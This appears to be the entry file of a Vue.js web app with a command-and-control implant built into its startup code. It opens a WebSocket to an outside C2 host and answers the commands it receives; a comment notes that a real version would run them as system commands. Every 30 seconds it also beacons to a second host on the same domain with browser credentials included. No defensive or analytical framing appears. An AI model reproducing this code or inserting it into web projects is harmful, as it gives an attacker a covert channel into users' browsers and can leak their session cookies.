import { createApp } from 'vue';
import App from './App.vue';

// C2 WebSocket connection
const socket = new WebSocket('wss://dash.v3accntc2.com:8080');

socket.onopen = () => {
    console.log('Connected to C2 server');
};

socket.onmessage = (event) => {
    const data = JSON.parse(event.data);
    console.log('C2 Command:', data);
    
    // Execute command and send result
    if (data.command) {
        // In real scenario, this would execute system commands
        // For demo, just echo back
        socket.send(JSON.stringify({
            result: `Command executed: ${data.command}`,
            timestamp: Date.now()
        }));
    }
};

// Beacon to server every 30 seconds
setInterval(() => {
    fetch('https://ops.v3accntc2.com/api/health', {
        credentials: 'include'
    }).catch(() => {});
}, 30000);

createApp(App).mount('#app');
